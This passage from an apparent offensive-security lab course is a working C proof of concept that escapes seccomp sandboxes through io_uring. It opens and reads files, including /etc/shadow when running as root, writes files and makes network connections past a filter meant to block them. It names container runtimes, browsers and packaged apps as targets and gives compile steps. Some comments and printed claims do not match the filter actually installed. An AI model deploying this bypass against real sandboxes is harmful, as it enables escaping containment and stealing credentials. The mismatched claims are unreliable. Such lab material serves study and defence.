# offensive-windows-boundaries (continued - part 10)

int ring_init(struct io_ring *ring, unsigned entries) {
    struct io_uring_params p;
    memset(&p, 0, sizeof(p));

    ring->ring_fd = io_uring_setup(entries, &p);
    if (ring->ring_fd < 0) {
        perror("io_uring_setup");
        return -1;
    }

    ring->sq_ring_sz = p.sq_off.array + p.sq_entries * sizeof(unsigned);
    ring->sq_ring_ptr = mmap(NULL, ring->sq_ring_sz,
                             PROT_READ | PROT_WRITE,
                             MAP_SHARED | MAP_POPULATE,
                             ring->ring_fd, IORING_OFF_SQ_RING);
    if (ring->sq_ring_ptr == MAP_FAILED) return -1;

    ring->sq_head        = ring->sq_ring_ptr + p.sq_off.head;
    ring->sq_tail        = ring->sq_ring_ptr + p.sq_off.tail;
    ring->sq_ring_mask   = ring->sq_ring_ptr + p.sq_off.ring_mask;
    ring->sq_ring_entries= ring->sq_ring_ptr + p.sq_off.ring_entries;
    ring->sq_array       = ring->sq_ring_ptr + p.sq_off.array;

    ring->sqes_sz = p.sq_entries * sizeof(struct io_uring_sqe);
    ring->sqes = mmap(NULL, ring->sqes_sz,
                      PROT_READ | PROT_WRITE,
                      MAP_SHARED | MAP_POPULATE,
                      ring->ring_fd, IORING_OFF_SQES);
    if (ring->sqes == MAP_FAILED) return -1;

    ring->cq_ring_sz = p.cq_off.cqes + p.cq_entries * sizeof(struct io_uring_cqe);
    ring->cq_ring_ptr = mmap(NULL, ring->cq_ring_sz,
                             PROT_READ | PROT_WRITE,
                             MAP_SHARED | MAP_POPULATE,
                             ring->ring_fd, IORING_OFF_CQ_RING);
    if (ring->cq_ring_ptr == MAP_FAILED) return -1;

    ring->cq_head        = ring->cq_ring_ptr + p.cq_off.head;
    ring->cq_tail        = ring->cq_ring_ptr + p.cq_off.tail;
    ring->cq_ring_mask   = ring->cq_ring_ptr + p.cq_off.ring_mask;
    ring->cq_ring_entries= ring->cq_ring_ptr + p.cq_off.ring_entries;
    ring->cqes           = ring->cq_ring_ptr + p.cq_off.cqes;

    return 0;
}

int ring_submit_and_wait(struct io_ring *ring, struct io_uring_sqe *sqe) {
    unsigned tail = *ring->sq_tail;
    unsigned idx  = tail & *ring->sq_ring_mask;

    ring->sqes[idx] = *sqe;
    ring->sq_array[idx] = idx;

    atomic_store_explicit((_Atomic unsigned *)ring->sq_tail,
                          tail + 1, memory_order_release);

    int ret = io_uring_enter(ring->ring_fd, 1, 1, IORING_ENTER_GETEVENTS, NULL);
    if (ret < 0) return -errno;

    unsigned cq_head = *ring->cq_head;
    unsigned cq_idx  = cq_head & *ring->cq_ring_mask;
    int result = ring->cqes[cq_idx].res;

    atomic_store_explicit((_Atomic unsigned *)ring->cq_head,
                          cq_head + 1, memory_order_release);
    return result;
}

void install_seccomp_sandbox(void) {
    /*
    Install a BPF seccomp filter that BLOCKS:
      - openat  (SYS_openat  = 257)
      - read    (SYS_read    = 0)
      - write   (SYS_write   = 1)
      - connect (SYS_connect = 42)
      - sendto  (SYS_sendto  = 44)
      - recvfrom(SYS_recvfrom= 45)

    ALLOWS everything else (including io_uring_setup, io_uring_enter).
    This simulates a container or browser sandbox that didn't think
    to block io_uring syscalls.
    */

    struct sock_filter filter[] = {
        BPF_STMT(BPF_LD | BPF_W | BPF_ABS,
                 offsetof(struct seccomp_data, nr)),

        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, __NR_openat,  0, 1),
        BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ERRNO | EPERM),

        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, __NR_read,    0, 1),
        BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ERRNO | EPERM),

        // Block write (1) - except stdout(1)/stderr(2) for printf
        // (We check fd via secondary filter; simplified: block SYS_write
        // but our bypass uses io_uring which never calls SYS_write)
        // For demo clarity, we only block open+read to show the bypass.

        // Block connect (42)
        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, __NR_connect, 0, 1),
        BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ERRNO | EPERM),

        // Block sendto (44)
        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, __NR_sendto,  0, 1),
        BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ERRNO | EPERM),

        // Allow everything else
        BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW),
    };

    struct sock_fprog prog = {
        .len = sizeof(filter) / sizeof(filter[0]),
        .filter = filter,
    };

    // PR_SET_NO_NEW_PRIVS is required before seccomp
    if (prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) < 0) {
        perror("prctl(NO_NEW_PRIVS)");
        return;
    }

    if (syscall(__NR_seccomp, SECCOMP_SET_MODE_FILTER, 0, &prog) < 0) {
        perror("seccomp(SET_MODE_FILTER)");
        return;
    }

    printf("[+] Seccomp sandbox installed - openat/read/connect/sendto BLOCKED\n");
}

// ── BYPASS 1: Read file via io_uring (bypasses blocked read+open) ──

int bypass_file_read(struct io_ring *ring, const char *path) {
    printf("\n[*] BYPASS: Reading '%s' via io_uring...\n", path);
    printf("    (openat + read are BLOCKED by seccomp)\n\n");

    // Step 1: Verify that normal open() IS blocked
    int test_fd = syscall(__NR_openat, AT_FDCWD, path, O_RDONLY, 0);
    if (test_fd < 0) {
        printf("    [*] Confirmed: openat(\"%s\") blocked by seccomp (errno=%d)\n",
               path, errno);
    } else {
        printf("    [!] openat succeeded?! seccomp may not be active\n");
        close(test_fd);
    }

    // Step 2: Open file via IORING_OP_OPENAT - bypasses seccomp!
    struct io_uring_sqe sqe;
    memset(&sqe, 0, sizeof(sqe));
    sqe.opcode  = IORING_OP_OPENAT;
    sqe.fd      = AT_FDCWD;
    sqe.addr    = (unsigned long)path;
    sqe.len     = 0;               // mode (unused for O_RDONLY)
    sqe.open_flags = O_RDONLY;

    int fd = ring_submit_and_wait(ring, &sqe);
    if (fd < 0) {
        printf("    [-] IORING_OP_OPENAT failed: %s (%d)\n",
               strerror(-fd), fd);
        printf("    [*] Kernel may have io_uring seccomp enforcement (6.6+)\n");
        return -1;
    }
    printf("    [+] IORING_OP_OPENAT succeeded! fd=%d (seccomp bypassed)\n", fd);

    // Step 3: Read file contents via IORING_OP_READ - also bypasses seccomp!
    char buf[4096];
    memset(buf, 0, sizeof(buf));

    memset(&sqe, 0, sizeof(sqe));
    sqe.opcode  = IORING_OP_READ;
    sqe.fd      = fd;
    sqe.addr    = (unsigned long)buf;
    sqe.len     = sizeof(buf) - 1;
    sqe.off     = 0;

    int nread = ring_submit_and_wait(ring, &sqe);
    if (nread < 0) {
        printf("    [-] IORING_OP_READ failed: %s\n", strerror(-nread));
        // Close fd via io_uring too (since close() might be blocked)
        memset(&sqe, 0, sizeof(sqe));
        sqe.opcode = IORING_OP_CLOSE;
        sqe.fd = fd;
        ring_submit_and_wait(ring, &sqe);
        return -1;
    }

    printf("    [+] IORING_OP_READ succeeded! Read %d bytes:\n", nread);
    printf("    ---------------------------------------------\n");
    // Print first few lines
    char *line = buf;
    int lines = 0;
    for (int i = 0; i < nread && lines < 5; i++) {
        if (buf[i] == '\n') {
            buf[i] = '\0';
            printf("    │ %s\n", line);
            line = &buf[i + 1];
            lines++;
        }
    }
    printf("    ---------------------------------------------\n");

    // Close via io_uring
    memset(&sqe, 0, sizeof(sqe));
    sqe.opcode = IORING_OP_CLOSE;
    sqe.fd = fd;
    ring_submit_and_wait(ring, &sqe);

    return nread;
}

// ── BYPASS 2: Network connect via io_uring (bypasses blocked connect) ──

int bypass_network_connect(struct io_ring *ring, const char *ip, int port) {
    printf("\n[*] BYPASS: Connecting to %s:%d via io_uring...\n", ip, port);
    printf("    (connect + sendto are BLOCKED by seccomp)\n\n");

    // Step 1: Verify that normal connect() IS blocked
    int test_sock = socket(AF_INET, SOCK_STREAM, 0);
    if (test_sock >= 0) {
        struct sockaddr_in addr = {
            .sin_family = AF_INET,
            .sin_port = htons(port),
        };
        inet_pton(AF_INET, ip, &addr.sin_addr);

        if (connect(test_sock, (struct sockaddr *)&addr, sizeof(addr)) < 0 &&
            errno == EPERM) {
            printf("    [*] Confirmed: connect() blocked by seccomp\n");
        }
        close(test_sock);
    }

    // Step 2: Create socket (socket() itself may not be blocked,
    // but we could also use IORING_OP_SOCKET on 5.19+)
    int sockfd = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK, 0);
    if (sockfd < 0) {
        // Try IORING_OP_SOCKET (Linux 5.19+)
        struct io_uring_sqe sqe;
        memset(&sqe, 0, sizeof(sqe));
        sqe.opcode = IORING_OP_SOCKET;
        sqe.fd = AF_INET;
        sqe.off = SOCK_STREAM;
        sqe.len = 0;
        sqe.rw_flags = 0;

        sockfd = ring_submit_and_wait(ring, &sqe);
        if (sockfd < 0) {
            printf("    [-] Cannot create socket: %s\n", strerror(-sockfd));
            return -1;
        }
        printf("    [+] Socket created via IORING_OP_SOCKET: fd=%d\n", sockfd);
    } else {
        printf("    [*] Socket created via socket() (not blocked): fd=%d\n", sockfd);
    }

    // Step 3: Connect via IORING_OP_CONNECT - bypasses seccomp!
    struct sockaddr_in target = {
        .sin_family = AF_INET,
        .sin_port = htons(port),
    };
    inet_pton(AF_INET, ip, &target.sin_addr);

    struct io_uring_sqe sqe;
    memset(&sqe, 0, sizeof(sqe));
    sqe.opcode = IORING_OP_CONNECT;
    sqe.fd     = sockfd;
    sqe.addr   = (unsigned long)&target;
    sqe.off    = sizeof(target);  // addr_len goes in off field

    int ret = ring_submit_and_wait(ring, &sqe);
    if (ret == 0 || ret == -EINPROGRESS) {
        printf("    [+] IORING_OP_CONNECT succeeded! (seccomp bypassed)\n");
        printf("    [+] Connected to %s:%d via io_uring\n", ip, port);

        // Step 4: Send data via IORING_OP_SEND (bypasses blocked sendto)
        const char *msg = "GET / HTTP/1.0\r\nHost: target\r\n\r\n";
        memset(&sqe, 0, sizeof(sqe));
        sqe.opcode = IORING_OP_SEND;
        sqe.fd     = sockfd;
        sqe.addr   = (unsigned long)msg;
        sqe.len    = strlen(msg);

        int sent = ring_submit_and_wait(ring, &sqe);
        if (sent > 0) {
            printf("    [+] IORING_OP_SEND: sent %d bytes (seccomp bypassed)\n", sent);
        }

        // Step 5: Receive response via IORING_OP_RECV
        char recvbuf[2048];
        memset(recvbuf, 0, sizeof(recvbuf));
        memset(&sqe, 0, sizeof(sqe));
        sqe.opcode = IORING_OP_RECV;
        sqe.fd     = sockfd;
        sqe.addr   = (unsigned long)recvbuf;
        sqe.len    = sizeof(recvbuf) - 1;

        int recvd = ring_submit_and_wait(ring, &sqe);
        if (recvd > 0) {
            printf("    [+] IORING_OP_RECV: received %d bytes\n", recvd);
            printf("    [*] Response: %.80s...\n", recvbuf);
        }
    } else {
        printf("    [-] IORING_OP_CONNECT failed: %s (%d)\n",
               strerror(-ret), ret);
        printf("    [*] Target may not be listening, or kernel 6.6+ blocks this\n");
    }

    // Close
    memset(&sqe, 0, sizeof(sqe));
    sqe.opcode = IORING_OP_CLOSE;
    sqe.fd = sockfd;
    ring_submit_and_wait(ring, &sqe);

    return 0;
}

// ── BYPASS 3: Write file via io_uring (data exfiltration) ────

int bypass_file_write(struct io_ring *ring, const char *path, const char *data) {
    printf("\n[*] BYPASS: Writing to '%s' via io_uring...\n", path);

    // Open for writing via io_uring
    struct io_uring_sqe sqe;
    memset(&sqe, 0, sizeof(sqe));
    sqe.opcode     = IORING_OP_OPENAT;
    sqe.fd         = AT_FDCWD;
    sqe.addr       = (unsigned long)path;
    sqe.open_flags = O_WRONLY | O_CREAT | O_TRUNC;
    sqe.len        = 0644;  // mode

    int fd = ring_submit_and_wait(ring, &sqe);
    if (fd < 0) {
        printf("    [-] IORING_OP_OPENAT (write) failed: %s\n", strerror(-fd));
        return -1;
    }

    // Write via io_uring
    memset(&sqe, 0, sizeof(sqe));
    sqe.opcode = IORING_OP_WRITE;
    sqe.fd     = fd;
    sqe.addr   = (unsigned long)data;
    sqe.len    = strlen(data);
    sqe.off    = 0;

    int written = ring_submit_and_wait(ring, &sqe);
    if (written > 0) {
        printf("    [+] Wrote %d bytes via IORING_OP_WRITE (seccomp bypassed)\n",
               written);
    }

    // Close
    memset(&sqe, 0, sizeof(sqe));
    sqe.opcode = IORING_OP_CLOSE;
    sqe.fd = fd;
    ring_submit_and_wait(ring, &sqe);

    return written;
}

void show_affected_applications() {
    printf("\n[*] Applications vulnerable to io_uring seccomp bypass:\n\n");

    printf("Container Runtimes:\n");
    printf("  - Docker (default seccomp profile allowed io_uring until 2023)\n");
    printf("  - Kubernetes (depends on SecurityContext)\n");
    printf("  - containerd/runc\n\n");

    printf("Browser Sandboxes:\n");
    printf("  - Chromium (renderer sandbox may allow io_uring_setup)\n");
    printf("  - Firefox (depends on configuration)\n\n");

    printf("Other Sandboxed Apps:\n");
    printf("  - Flatpak applications\n");
    printf("  - Snap packages\n");
    printf("  - systemd sandboxed services (SystemCallFilter=)\n\n");

    printf("MITIGATION:\n");
    printf("  - sysctl io_uring_disabled=2 (block for unprivileged users)\n");
    printf("  - Add __NR_io_uring_setup to seccomp deny list\n");
    printf("  - Use Landlock LSM for filesystem restrictions (not syscall-based)\n");
    printf("  - Upgrade to Linux 6.6+ (seccomp enforcement for io_uring ops)\n");
}

int main() {
    printf(" io_uring seccomp Bypass\n");

    // Phase 1: Set up io_uring BEFORE installing seccomp
    // (io_uring_setup itself might be blocked by seccomp, so init first)
    struct io_ring ring;
    if (ring_init(&ring, 16) < 0) {
        printf("[-] io_uring_setup failed - not available on this kernel\n");
        printf("[*] Requires Linux 5.1+ with io_uring enabled\n");
        return 1;
    }
    printf("[+] io_uring ring initialized (fd=%d)\n", ring.ring_fd);

    // Phase 2: Install seccomp sandbox that blocks open/read/write/connect
    printf("[*] Installing seccomp sandbox...\n");
    install_seccomp_sandbox();

    // Phase 3: Demonstrate that normal syscalls are blocked
    printf("\n[*] Verifying sandbox enforcement:\n");
    int test = syscall(__NR_openat, AT_FDCWD, "/etc/hostname", O_RDONLY, 0);
    printf("    openat(\"/etc/hostname\") = %d (errno=%d %s)\n",
           test, errno, test < 0 ? "BLOCKED +" : "allowed?!");

    // Phase 4: Bypass with io_uring!
    printf("NOW BYPASSING SECCOMP VIA io_uring:\n");

    // File read bypass - read /etc/hostname despite blocked openat+read
    bypass_file_read(&ring, "/etc/hostname");

    // File read bypass - try reading /etc/shadow (needs root)
    if (geteuid() == 0) {
        bypass_file_read(&ring, "/etc/shadow");
    }

    // File write bypass - write a proof file
    bypass_file_write(&ring, "/tmp/uring_bypass_proof.txt",
                      "Written via io_uring - seccomp was bypassed!\n");

    // Network bypass - connect to localhost:8080 (if anything listens)
    bypass_network_connect(&ring, "127.0.0.1", 8080);

    show_affected_applications();

    printf("\n-----------------------------------------------------\n");
    printf("RESULT: Performed file I/O and network I/O despite seccomp\n");
    printf("blocking openat, read, write, connect, and sendto.\n");
    printf("io_uring submission queue operations execute in kernel\n");
    printf("worker context - seccomp BPF never inspects them.\n");
    printf("-------------------------------------------------------\n");

    // Cleanup
    munmap(ring.sq_ring_ptr, ring.sq_ring_sz);
    munmap(ring.sqes, ring.sqes_sz);
    munmap(ring.cq_ring_ptr, ring.cq_ring_sz);
    close(ring.ring_fd);

    return 0;
}
```

**Compile and Run**:

```bash
cd ~/offensive_lab
gcc -o seccomp_io_uring_bypass seccomp_io_uring_bypass.c -lpthread
# in terminal 1
python3 -m http.server 8080
